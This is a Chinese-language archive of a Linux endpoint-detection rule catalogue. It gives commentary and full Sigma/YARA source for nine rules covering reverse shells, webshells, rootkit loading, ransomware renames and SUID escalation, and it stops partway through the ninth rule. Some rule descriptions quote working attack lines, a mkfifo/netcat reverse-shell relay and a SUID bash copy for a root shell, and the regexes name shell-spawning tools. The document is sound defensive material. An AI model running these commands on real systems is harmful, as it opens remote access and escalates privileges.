# Rustinel 规则库 · Linux（31 条）

> 来源：https://rustinel.io/rules/
> 保存日期：2026-11-13
> 归类：`edr/rules`

Linux 共 31 条：Sigma 28 条，YARA 3 条。High 14、Medium 14、Low 2、Informational 1。没有 Critical。

目录页原文：

> The official, curated library of open-source endpoint detections for Rustinel, **Sigma** rules, **YARA** rules and **IOC** sets for Windows, Linux and macOS, every one mapped to MITRE ATT&CK and ready to load into the engine.

页面标注：120 detections，71 ATT&CK techniques，8 curated packs，3 platforms。页脚为 v1.9.1、Apache 2.0。

本文件保存的是 [https://rustinel.io/rules/](https://rustinel.io/rules/) 目录页上该平台的全部条目，不是每条规则详情页里的 Sigma/YARA 源码。目录页没有单独的「使用场景」栏。每条分成三块：

- **页面原文**：目录页上的说明，不改写。
- **说明**：这段原文的中文。
- **使用场景**：只整理原文已经写明的攻击情形、命中条件、前置条件和缺口。原文没写的不补。

## 目录

1. [Backdoor Account Creation (Duplicate UID 0)](#backdoor-account-creation-duplicate-uid-0) · Sigma · 高 · T1136.001
2. [Dynamic Linker Hijacking via ld.so.preload](#dynamic-linker-hijacking-via-ld-so-preload) · Sigma · 高 · T1574.006
3. [Kernel Module Load from Suspicious Path](#kernel-module-load-from-suspicious-path) · Sigma · 高 · T1014 T1547.006
4. [Linux Reverse Shell via /dev/tcp](#linux-reverse-shell-via-dev-tcp) · Sigma · 高 · T1059.004 T1105
5. [Linux Web Server Spawning Interactive Shell](#linux-web-server-spawning-interactive-shell) · Sigma · 高 · T1059.004 T1505.003
6. [Mass File Rename to Ransomware-Style Extension (Linux)](#mass-file-rename-to-ransomware-style-extension-linux) · Sigma · 高 · T1486
7. [Msfvenom Meterpreter Stager](#msfvenom-meterpreter-stager) · YARA · 高 · T1105
8. [Netcat or Socat Reverse Shell Execution](#netcat-or-socat-reverse-shell-execution) · Sigma · 高 · T1059.004 T1071
9. [Shell Running as Root Through a SUID Binary](#shell-running-as-root-through-a-suid-binary) · Sigma · 高 · T1548.001
10. [Sliver Implant](#sliver-implant) · YARA · 高 · T1219
11. [SSH authorized_keys Written](#ssh-authorized-keys-written) · Sigma · 高 · T1098.004
12. [SSH Daemon Configuration Tampering](#ssh-daemon-configuration-tampering) · Sigma · 高 · T1098.004 T1562.001
13. [Sudoers Configuration Tampering](#sudoers-configuration-tampering) · Sigma · 高 · T1548.003
14. [Webshell Written by Web-Server Process](#webshell-written-by-web-server-process) · Sigma · 高 · T1505.003
15. [Base64-Decode Piped to Shell](#base64-decode-piped-to-shell) · Sigma · 中 · T1027 T1059.004
16. [Cron Job Persistence](#cron-job-persistence) · Sigma · 中 · T1053.003
17. [DNS Query to Tunnel Service (Linux)](#dns-query-to-tunnel-service-linux) · Sigma · 中 · T1090 T1572
18. [Linux Download and Execute Piped to Shell](#linux-download-and-execute-piped-to-shell) · Sigma · 中 · T1059.004 T1105
19. [Outbound Network Connection from Shell Binary](#outbound-network-connection-from-shell-binary) · Sigma · 中 · T1059.004
20. [Security Service Stop (auditd / AppArmor / SELinux / EDR)](#security-service-stop-auditd-apparmor-selinux-edr) · Sigma · 中 · T1562.001
21. [Shell History Destroyed in Place](#shell-history-destroyed-in-place) · Sigma · 中 · T1070.003
22. [Shell History File Deleted](#shell-history-file-deleted) · Sigma · 中 · T1070.003
23. [Shell History File Renamed Away](#shell-history-file-renamed-away) · Sigma · 中 · T1070.003
24. [Shell Profile / RC File Persistence](#shell-profile-rc-file-persistence) · Sigma · 中 · T1546.004
25. [SUID/SGID Bit Added via chmod](#suid-sgid-bit-added-via-chmod) · Sigma · 中 · T1548.001
26. [System Log Clearing (journal and /var/log)](#system-log-clearing-journal-and-var-log) · Sigma · 中 · T1070.002
27. [Systemd Unit Persistence](#systemd-unit-persistence) · Sigma · 中 · T1543.002
28. [udev Rules Persistence](#udev-rules-persistence) · Sigma · 中 · T1547
29. [Execution from World-Writable / Temporary Directory (Hunting)](#execution-from-world-writable-temporary-directory-hunting) · Sigma · 低 · T1059.004
30. [XMRig Coinminer](#xmrig-coinminer) · YARA · 低 · T1496
31. [File Renamed to Ransomware-Style Extension (Linux)](#file-renamed-to-ransomware-style-extension-linux) · Sigma · 信息 · T1486

## 1. Backdoor Account Creation (Duplicate UID 0)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1136.001 |

### 页面原文

Detects useradd or usermod setting an account's UID to 0, a second root-equivalent account. The UID itself is required: `-o`/`--non-unique` only permits a duplicate UID and is routine for other values, so it never matches on its own. Nobody legitimately creates a duplicate UID-0 user; this is classic persistence after webserver or SSH compromise and the Linux parity for the macOS local-admin rule.

### 说明

检测 `useradd` 或 `usermod` 把账号的 UID 设成 0，也就是第二个等价于 root 的账号。必须出现 UID 本身：`-o` / `--non-unique` 只是允许重复 UID，对别的 UID 也很常见，单独出现不会命中。没有正当理由去创建第二个 UID 0 用户。这是 Web 服务器或 SSH 被攻破之后的典型持久化，也是 macOS「本地管理员」规则在 Linux 上的对应物。

### 使用场景

- 场景：Web 或 SSH 失陷后留下一个 UID 0 后门账号。
- 命中条件：命令行里真的把 UID 设为 0。
- 不覆盖：只出现 `-o` 或 `--non-unique`、UID 不是 0。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_backdoor_account.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Backdoor Account Creation (Duplicate UID 0)
id: 66fd4673-d86b-41d1-ba33-60d7c66dc962
status: experimental
description: >
  Detects useradd or usermod setting an account's UID to 0, a second
  root-equivalent account. The UID itself is required: `-o`/`--non-unique` only
  permits a duplicate UID and is routine for other values, so it never matches on
  its own. Nobody legitimately creates a duplicate UID-0 user; this is classic
  persistence after webserver or SSH compromise and the Linux parity for the macOS
  local-admin rule.
references:
  - https://attack.mitre.org/techniques/T1136/001/
author: rustinel-rules
date: 2026-07-09
modified: 2026-10-08
tags:
  - attack.persistence
  - attack.t1136.001
logsource:
  category: process_creation
  product: linux
detection:
  selection_tool:
    Image|endswith:
      - '/useradd'
      - '/usermod'
  selection_uid0:
    # -u 0, -u0, -ou 0, --uid 0, --uid=0; the value must be exactly 0, so
    # -u 1000 and -u 0123 do not match.
    CommandLine|re: '(^|\s)(-[a-zA-Z]*u\s*|--uid[\s=])0(\s|$)'
  condition: selection_tool and selection_uid0
falsepositives:
  - None expected; investigate any duplicate or manual UID-0 account creation.
level: high
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
```

## 2. Dynamic Linker Hijacking via ld.so.preload

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1574.006 |

### 页面原文

Detects creation of /etc/ld.so.preload, which forces a shared object to be loaded into every dynamically linked process. This file does not exist by default and its creation is a strong, low-noise indicator of a userland rootkit or persistence mechanism.

### 说明

检测创建 `/etc/ld.so.preload`。这个文件会强迫每一个动态链接的进程加载指定的共享对象。它默认不存在，被创建是用户态 rootkit 或持久化的强信号，噪声低。

### 使用场景

- 场景：用户态 rootkit，或让后续每个动态链接进程都加载攻击者的 so。
- 命中条件：该文件被创建。
- 不覆盖：原文只写了创建，没有写对已有文件的修改；也看不见链接器是否真的加载了那个 so。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_ldso_preload_hijack.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Dynamic Linker Hijacking via ld.so.preload
id: 0a1b2c3d-4e5f-4061-8a72-9b0c1d2e3f40
status: experimental
description: >
  Detects creation of /etc/ld.so.preload, which forces a shared object to be
  loaded into every dynamically linked process. This file does not exist by
  default and its creation is a strong, low-noise indicator of a userland
  rootkit or persistence mechanism.
references:
  - https://attack.mitre.org/techniques/T1574/006/
author: rustinel-rules
date: 2026-06-04
tags:
  - attack.persistence
  - attack.privilege-escalation
  - attack.defense-evasion
  - attack.t1574.006
logsource:
  category: file_event
  product: linux
detection:
  selection:
    TargetFilename|endswith: '/etc/ld.so.preload'
  condition: selection
falsepositives:
  - Rare legitimate use of global library preloading by some security or APM agents.
level: high
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: low
  test_status: atomic
```

## 3. Kernel Module Load from Suspicious Path

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1014 T1547.006 |

### 页面原文

Detects a kernel module loaded from a world-writable or user-owned path (/tmp, /dev/shm, /var/tmp, /home). This is the highest-impact Linux persistence - rootkit installation (Diamorphine descendants, cryptomining rootkits) - with a cheap, low-false-positive signal on servers. `insmod` takes a file path, so any such path on its command line is the signal. `modprobe` normally takes a module name, so it only matches when it is handed a `.ko` file in one of those paths, or a configuration file there via `-C` / `--config`, which redirects the module aliases and install commands it runs.

### 说明

检测从全局可写或用户拥有的路径加载内核模块，路径包括 `/tmp`、`/dev/shm`、`/var/tmp`、`/home`。这是影响最大的一类 Linux 持久化，也就是安装 rootkit（Diamorphine 一系、挖矿 rootkit），在服务器上信号便宜、误报低。`insmod` 收的是文件路径，命令行上出现这类路径就是信号。`modprobe` 通常收的是模块名，所以只有两种情况才匹配：交给它这些路径下的 `.ko`，或者用 `-C` / `--config` 指向那里的配置文件，从而改掉它要执行的模块别名和 install 命令。

### 使用场景

- 场景：从可写目录安装内核模块或 rootkit。
- 命中条件：`insmod` 的路径落在上述目录；或 `modprobe` 拿到这些目录里的 `.ko`，或 `-C` / `--config` 指向那里。
- 不覆盖：`modprobe` 只写正常模块名。这是命令行证据，不是内核的模块加载事件。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_kmod_load_susp_path.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Kernel Module Load from Suspicious Path
id: 3f32d825-006a-45e9-b5a9-6e7edeeff13c
status: experimental
description: >
  Detects a kernel module loaded from a world-writable or user-owned path
  (/tmp, /dev/shm, /var/tmp, /home). This is the highest-impact Linux persistence
  — rootkit installation (Diamorphine descendants, cryptomining rootkits) — with a
  cheap, low-false-positive signal on servers.
  `insmod` takes a file path, so any such path on its command line is the signal.
  `modprobe` normally takes a module name, so it only matches when it is handed a
  `.ko` file in one of those paths, or a configuration file there via `-C` /
  `--config`, which redirects the module aliases and install commands it runs.
references:
  - https://attack.mitre.org/techniques/T1547/006/
  - https://attack.mitre.org/techniques/T1014/
author: rustinel-rules
date: 2026-07-09
modified: 2026-10-08
tags:
  - attack.persistence
  - attack.defense-evasion
  - attack.t1547.006
  - attack.t1014
logsource:
  category: process_creation
  product: linux
detection:
  selection_insmod:
    Image|endswith: '/insmod'
    CommandLine|contains:
      - '/tmp/'
      - '/dev/shm/'
      - '/var/tmp/'
      - '/home/'
  selection_modprobe_module:
    Image|endswith: '/modprobe'
    CommandLine|re: '\s(/tmp/|/dev/shm/|/var/tmp/|/home/)\S*\.ko(\.[a-z0-9]+)?(\s|$)'
  selection_modprobe_config:
    Image|endswith: '/modprobe'
    CommandLine|re: '\s(-C\s*|--config[\s=])(/tmp/|/dev/shm/|/var/tmp/|/home/)'
  condition: 1 of selection_*
falsepositives:
  - Kernel developers building modules on workstations; near zero on servers.
level: high
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
```

## 4. Linux Reverse Shell via /dev/tcp

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1105 |

### 页面原文

Detects shell command lines that use the /dev/tcp pseudo-device for an interactive reverse shell. /dev/tcp is a feature of bash and ksh93, not of dash, busybox ash or zsh, so only those shells are matched; a reverse shell launched through `sh -c` is still caught on the bash process it starts. This is a high-confidence post-exploitation technique and is suitable for the Essential Linux tier when command-line telemetry is available.

### 说明

检测用 `/dev/tcp` 伪设备做交互式反弹 shell 的 shell 命令行。`/dev/tcp` 是 bash 和 ksh93 的功能，不是 dash、busybox ash 或 zsh 的，所以只匹配这些 shell。经 `sh -c` 拉起的反弹 shell，仍会打在它启动的那个 bash 进程上。这是高置信的后渗透技术；有命令行遥测时，适合放进 Essential Linux 层。

### 使用场景

- 场景：bash 或 ksh93 上的交互式反弹 shell。
- 命中条件：命令行使用 `/dev/tcp`，且进程是 bash 或 ksh93。`sh -c` 拉起的，打在随后的 bash 上。
- 依赖：命令行遥测。
- 不覆盖：dash、busybox ash、zsh。原文把这条限定为交互式反弹 shell。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_shell_dev_tcp_reverse_shell.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Linux Reverse Shell via /dev/tcp
id: a3c5c821-004a-4e52-8684-0f7f9ea0404c
status: experimental
description: >
  Detects shell command lines that use the /dev/tcp pseudo-device for an
  interactive reverse shell. /dev/tcp is a feature of bash and ksh93, not of
  dash, busybox ash or zsh, so only those shells are matched; a reverse shell
  launched through `sh -c` is still caught on the bash process it starts. This is
  a high-confidence post-exploitation technique and is suitable for the Essential
  Linux tier when command-line telemetry is available.
references:
  - https://attack.mitre.org/techniques/T1059/004/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-08
tags:
  - attack.execution
  - attack.command-and-control
  - attack.t1059.004
  - attack.t1105
logsource:
  category: process_creation
  product: linux
detection:
  selection_shell:
    Image|endswith:
      - '/bash'
      - '/ksh'
      - '/ksh93'
  selection_dev_tcp:
    CommandLine|contains: '/dev/tcp/'
  selection_redirect:
    # A shell stream wired to the socket: `>& /dev/tcp/...`, a trailing `0>&1`,
    # or `exec N<>/dev/tcp/...` followed by fd duplication. A bare
    # `echo > /dev/tcp/host/80` port check does not match.
    CommandLine|re:
      - '>&\s*/dev/tcp/'
      - '/dev/tcp/\S*\s+[0-9]?[<>]&[0-9]'
      - '<>\s*/dev/tcp/.*[<>]&[0-9]'
  condition: selection_shell and selection_dev_tcp and selection_redirect
falsepositives:
  - None expected; legitimate shell use of /dev/tcp with interactive stream redirection is rare.
level: high
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
```

## 5. Linux Web Server Spawning Interactive Shell

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1505.003 |

### 页面原文

Detects web server or application runtime processes spawning command shells. This parent-child relationship is a strong signal of web shell execution, exploitation of a web-facing service, or malicious post-exploitation.

### 说明

检测 Web 服务器或应用运行时进程拉起命令 shell。这种父子关系是 Webshell 被执行、面向公网的服务被利用，或恶意后渗透的强信号。

### 使用场景

- 场景：Webshell 执行，或 Web 服务被利用后拉起 shell。
- 命中条件：Web / 应用运行时进程派生出命令 shell。
- 说明：原文这一条没有列出进程名。具体进程名写在「Web 进程写入 Webshell」那一条里。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_webserver_spawns_shell.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Linux Web Server Spawning Interactive Shell
id: 8fd4d1d9-38cf-4704-8009-00e41a009c98
status: experimental
description: >
  Detects web server or application runtime processes spawning command shells.
  This parent-child relationship is a strong signal of web shell execution,
  exploitation of a web-facing service, or malicious post-exploitation.
references:
  - https://attack.mitre.org/techniques/T1059/004/
  - https://attack.mitre.org/techniques/T1505/003/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-01
tags:
  - attack.execution
  - attack.persistence
  - attack.t1059.004
  - attack.t1505.003
logsource:
  category: process_creation
  product: linux
detection:
  selection_parent:
    ParentImage|endswith:
      - '/apache2'
      - '/httpd'
      - '/nginx'
      - '/uwsgi'
      - '/gunicorn'
      - '/tomcat'
      - '/java'
  selection_parent_php:
    # php, php-fpm and php-cgi, including the versioned names Debian and
    # Ubuntu install (php8.2, php-fpm8.2).
    ParentImage|re: '/php(-fpm|-cgi)?[0-9.]*$'
  selection_shell:
    Image|endswith:
      - '/bash'
      - '/sh'
      - '/zsh'
      - '/dash'
      - '/nc'
      - '/ncat'
      - '/socat'
  selection_shell_interpreter:
    # python, python3, python3.12, perl, perl5.36 ...
    Image|re: '/(python|perl)[0-9.]*$'
  condition: 1 of selection_parent* and 1 of selection_shell*
falsepositives:
  - Web hosting control panels, deployment hooks or diagnostics that intentionally spawn shells from web runtimes.
level: high
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
```

## 6. Mass File Rename to Ransomware-Style Extension (Linux)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1486 |

### 页面原文

Detects one process renaming at least 50 files to a ransomware-style extension within a minute, the signature of file-encrypting ransomware stamping its extension on victim files. A single rename or a handful (an encryption utility, a backup job) stays below the threshold. Correlates the matches of "File Renamed to Ransomware-Style Extension (Linux)" per process ID. Raise or lower the threshold to tune; ransomware that renames to a random or unlisted extension is not seen.

### 说明

检测一个进程在一分钟内把至少 50 个文件重命名成勒索软件风格的扩展名。这是加密型勒索软件给受害者文件打扩展名的特征。一次或少量重命名（加密工具、备份作业）低于阈值。它按进程 ID 关联「File Renamed to Ransomware-Style Extension (Linux)」的命中。阈值可以调高或调低。改成随机扩展名，或改成名单里没有的扩展名的勒索软件，看不见。

### 使用场景

- 场景：勒索软件批量盖扩展名。
- 命中条件：同一进程、一分钟内、至少 50 次，且基规则已经命中。
- 依赖：必须和 Informational 基规则一起加载。
- 不覆盖：不到 50 次；扩展名不在名单里或是随机的。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_rename_lnx_ransomware_mass_rename.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Mass File Rename to Ransomware-Style Extension (Linux)
id: ae619e3b-9950-4cec-89f0-8874c142197b
status: experimental
description: >
  Detects one process renaming at least 50 files to a ransomware-style extension
  within a minute, the signature of file-encrypting ransomware stamping its
  extension on victim files. A single rename or a handful (an encryption
  utility, a backup job) stays below the threshold. Correlates the matches of
  "File Renamed to Ransomware-Style Extension (Linux)" per process ID.
  Raise or lower the threshold to tune; ransomware that renames to a random or
  unlisted extension is not seen.
references:
  - https://attack.mitre.org/techniques/T1486/
author: rustinel-rules
date: 2026-10-08
tags:
  - attack.impact
  - attack.t1486
correlation:
  type: event_count
  rules:
    - 8bebbe9b-32c6-4350-a686-7fbd7a55fcbb
  group-by:
    - ProcessId
  timespan: 1m
  condition:
    gte: 50
falsepositives:
  - Bulk encryption or archiving jobs that name every output .enc or .crypt.
    Filter the process image on the base rule.
level: high
rustinel:
  telemetry:
    - file_rename
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "gte"
      guidance: "Raise the count if a bulk-archiving job approaches 50 matching renames a minute; lower it only with the base rule's Image filter in place."
    - surface: "Image"
      guidance: "Filter the encryption or backup tool on the base rule, not here: the correlation counts only what the base rule matches."
  negatives:
    - reason: "49 ransomware-style renames from one process, one below the threshold"
      fields:
        TargetFilename: "/home/alice/docs/doc.locked"
        Image: "/usr/bin/python3"
        count: 49
    - reason: "many renames to an ordinary extension"
      fields:
        TargetFilename: "/home/alice/docs/photo.bak"
        Image: "/usr/bin/python3"
        count: 80
```

## 7. Msfvenom Meterpreter Stager

| 项 | 内容 |
|----|------|
| 引擎 | YARA |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1105 |

### 页面原文

Detects Metasploit / Mettle (Linux Meterpreter) stage markers in ELF images: a payload-identity string together with a Meterpreter channel or stdapi command string. Static match only; it shows a Meterpreter-style payload is on disk, not that it was run.

### 说明

在 ELF 映像里检测 Metasploit / Mettle（Linux Meterpreter）的阶段标记：一段载荷身份字符串，加上 Meterpreter 通道或 stdapi 命令字符串。只做静态匹配。它表明磁盘上有 Meterpreter 风格的载荷，不表明已经运行。

### 使用场景

- 场景：磁盘上的 Linux Meterpreter / Mettle 阶段。
- 命中条件：YARA 在 ELF 里同时看到身份字符串和通道或 stdapi 字符串。
- 不覆盖：不证明进程已经执行。没有这些字符串的样本不匹配。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/yara/linux/lnx_msfvenom_stager.yar`。下面是该文件全文，检测逻辑在 `condition` 段。

```yara
rule lnx_msfvenom_meterpreter_stager
{
    meta:
        id = "yara-lnx-msfvenom-stager"
        description = "Detects Metasploit / Mettle (Linux Meterpreter) stage markers in ELF images: a payload-identity string together with a Meterpreter channel or stdapi command string. Static match only; it shows a Meterpreter-style payload is on disk, not that it was run."
        author = "rustinel-rules"
        date = "2026-07-09"
        reference = "https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter.html"
        attack = "T1105"
        level = "high"
        severity = "high"
        os = "linux"
        telemetry = "file_scan"
        expected_false_positive_level = "low"
        test_status = "atomic"

    strings:
        $id1 = "mettle" ascii nocase
        $id2 = "libmettle" ascii nocase
        $id3 = "meterpreter" ascii nocase
        $cmd1 = "core_channel_open" ascii nocase
        $cmd2 = "stdapi_" ascii nocase
    condition:
        uint32(0) == 0x464c457f and filesize < 50MB and
        // Metasploit has no ATT&CK software entry, so there is no software id.
        // One payload-identity marker plus one command/loader marker.
        any of ($id*) and any of ($cmd*)
}
```

## 8. Netcat or Socat Reverse Shell Execution

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1071 |

### 页面原文

Detects netcat or socat invoked with an execute flag, the classic pattern for a reverse or bind shell (nc -e / --exec, socat EXEC: / SYSTEM:), and the named-pipe relay used with netcat builds that have no -e flag (OpenBSD nc, the default on Debian and Ubuntu): mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc host port > /tmp/f. In that form nc's own command line is innocuous, so the relay is matched on the shell that runs the pipeline. Together with the existing /dev/tcp rule this closes the dominant Linux reverse-shell primitives after initial access. Note: on Linux CommandLine is best-effort /proc enrichment; the execute-flag selections below require it, so a very short-lived nc/socat may instead be caught only by its network-channel counterpart rule.

### 说明

检测带执行开关调用的 netcat 或 socat，也就是反弹或绑定 shell 的经典写法（`nc -e` / `--exec`，`socat EXEC:` / `SYSTEM:`），以及没有 `-e` 的 netcat 所用的命名管道中继。OpenBSD nc 是 Debian 和 Ubuntu 的默认，没有 `-e`。中继形态是 `mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc host port > /tmp/f`。这种写法里 nc 自己的命令行是无害的，所以匹配的是跑这条管道的 shell。它和已有的 `/dev/tcp` 规则一起，覆盖初始访问之后主要的 Linux 反弹 shell 原语。Linux 上 `CommandLine` 是尽力而为的 `/proc` 富化；执行开关这些选择依赖命令行，所以寿命极短的 nc/socat 可能只被网络侧的对应规则接住。

### 使用场景

- 场景：nc/socat 反弹或绑定 shell，以及没有 `-e` 时的 mkfifo 中继。
- 命中条件：nc/socat 命令行带执行开关；或者 shell 命令行是上述命名管道中继。
- 依赖：执行开关依赖 `/proc` 命令行。命令行竞赛失败时，可能只剩网络侧规则。
- 不覆盖：nc 自己那条不含 `-e`、也不在 shell 管道里的命令行。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_nc_exec_reverse_shell.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Netcat or Socat Reverse Shell Execution
id: 1adaaaca-bfcf-46fe-9bd1-4b475d7bc827
status: experimental
description: >
  Detects netcat or socat invoked with an execute flag, the classic pattern for
  a reverse or bind shell (nc -e / --exec, socat EXEC: / SYSTEM:), and the
  named-pipe relay used with netcat builds that have no -e flag (OpenBSD nc,
  the default on Debian and Ubuntu): mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 |
  nc host port > /tmp/f. In that form nc's own command line is innocuous, so the
  relay is matched on the shell that runs the pipeline. Together with the
  existing /dev/tcp rule this closes the dominant Linux reverse-shell
  primitives after initial access.
  Note: on Linux CommandLine is best-effort /proc enrichment; the execute-flag
  selections below require it, so a very short-lived nc/socat may instead be
  caught only by its network-channel counterpart rule.
references:
  - https://attack.mitre.org/techniques/T1059/004/
  - https://attack.mitre.org/techniques/T1071/
author: rustinel-rules
date: 2026-07-09
modified: 2026-10-08
tags:
  - attack.execution
  - attack.command-and-control
  - attack.t1059.004
  - attack.t1071
logsource:
  category: process_creation
  product: linux
detection:
  selection_nc:
    Image|endswith:
      - '/nc'
      - '/ncat'
      - '/netcat'
    # -e/-c (also clustered, as in -lvnp... -e) followed by a shell, or a long
    # exec option. A bare `-c` is not enough: OpenBSD nc uses it for TLS.
    CommandLine|re:
      - '\s-[a-zA-Z]*[ec]\s+[''"]?(\S*/)?(ba|da|z|k|c|tc)?sh([''"\s]|$)'
      - '\s--(sh-|lua-)?exec[\s=]'
  selection_socat:
    Image|endswith: '/socat'
    CommandLine|contains:
      - 'exec:'
      - 'EXEC:'
      - 'system:'
      - 'SYSTEM:'
  selection_fifo_shell:
    Image|endswith:
      - '/bash'
      - '/sh'
      - '/dash'
      - '/zsh'
      - '/ksh'
      - '/busybox'
  selection_fifo_pipe:
    CommandLine|contains:
      - 'mkfifo '
      - 'mknod '
  selection_fifo_client:
    CommandLine|re: '(^|[\s|;/])(nc|ncat|netcat|telnet)\s'
  selection_fifo_interpreter:
    # A shell inside the pipeline, not the shell running it: piped into
    # (| /bin/sh) or started interactive after a separator (; sh -i < /tmp/f).
    CommandLine|re:
      - '\|\s*(\S*/)?(ba|da|z|k)?sh(\s|$)'
      - '[;&]\s*(\S*/)?(ba|da|z|k)?sh\s+-i'
  condition: >
    selection_nc or selection_socat
    or (selection_fifo_shell and selection_fifo_pipe and selection_fifo_client
    and selection_fifo_interpreter)
falsepositives:
  - Rare container entrypoints that use socat exec; add a parent-image filter if
    needed.
level: high
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
```

## 9. Shell Running as Root Through a SUID Binary

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1548.001 |

### 页面原文

Detects a shell started with an effective UID of 0 while its real UID is not root. That combination only arises when a set-uid-root shell copy (the classic `cp /bin/bash /tmp/x; chmod u+s /tmp/x; /tmp/x -p`) is executed by an unprivileged user, or when a vulnerable set-uid binary hands over a root shell. It is the execution half of the SUID persistence/escalation pair whose creation half is the `chmod +s` rule. Ordinary `sudo` and `su` set the real UID to root as well, so they do not match. Requires the credential fields Rustinel populates from v1.6.0.

### 说明

检测 effective UID 为 0、而 real UID 不是 root 的 shell。这种组合只出现在两种情况：非特权用户执行了一份 setuid-root 的 shell 副本（经典写法是 `cp /bin/bash /tmp/x; chmod u+s /tmp/x; /tmp/x -p`），或者一个有漏洞的 setuid 二进制交出了 root shell。它是 SUID 持久化/提权这一对里的执行一半，创建一半是 `chmod +s` 那条规则。普通的 `sudo` 和 `su` 会把 real UID 也设成 root，所以不匹配。依赖 Rustinel 从 v1.6.0 起填充的凭据字段。

### 使用场景

- 场景：非 root 用户通过 SUID shell 拿到 euid 0，或 setuid 程序交出 root shell。
- 命中条件：shell 的 effective UID 是 0，real UID 不是 root。
- 依赖：v1.6.0 起的凭据字段。
- 不覆盖：`sudo` 和 `su`（它们会把 real UID 也改成 root）。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_suid_shell_euid0.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Shell Running as Root Through a SUID Binary
id: b5df6758-24ff-49c0-ba6e-c67760177ddb
status: experimental
description: >
  Detects a shell started with an effective UID of 0 while its real UID is not
  root. That combination only arises when a set-uid-root shell copy (the classic
  `cp /bin/bash /tmp/x; chmod u+s /tmp/x; /tmp/x -p`) is executed by an
  unprivileged user, or when a vulnerable set-uid binary hands over a root
  shell. It is the execution half of the SUID persistence/escalation pair whose
  creation half is the `chmod +s` rule. Ordinary `sudo` and `su` set the real UID
  to root as well, so they do not match.
  Requires the credential fields Rustinel populates from v1.6.0.
references:
  - https://attack.mitre.org/techniques/T1548/001/
  - https://gtfobins.github.io/gtfobins/bash/#suid
author: rustinel-rules
date: 2026-10-08
tags:
  - attack.privilege-escalation
  - attack.persistence
  - attack.t1548.001
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    Image|endswith:
      - '/bash'
      - '/sh'
      - '/dash'
      - '/zsh'
      - '/ksh'
    EffectiveUserId: '0'
  filter_real_root:
    RealUserId: '0'
  condition: selection and not filter_real_root
falsepositives:
  - Site-specific set-uid-root wrapper scripts or login helpers that exec a
    shell with the caller's real UID. Filter the Image or ParentImage.
level: high
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
  tuning:
    - surface: "filter_real_root"
      guidance: "Add a RealUserId or ParentImage filter for a site-specific set-uid-root wrapper that execs a shell."
    - surface: "Image"
      guidance: "Extend the shell list only for an interpreter that is installed set-uid-root by design."
  negatives:
    - reason: "sudo shell: real and effective UID both root"
      fields:
        Image: "/bin/bash"
        EffectiveUserId: "0"
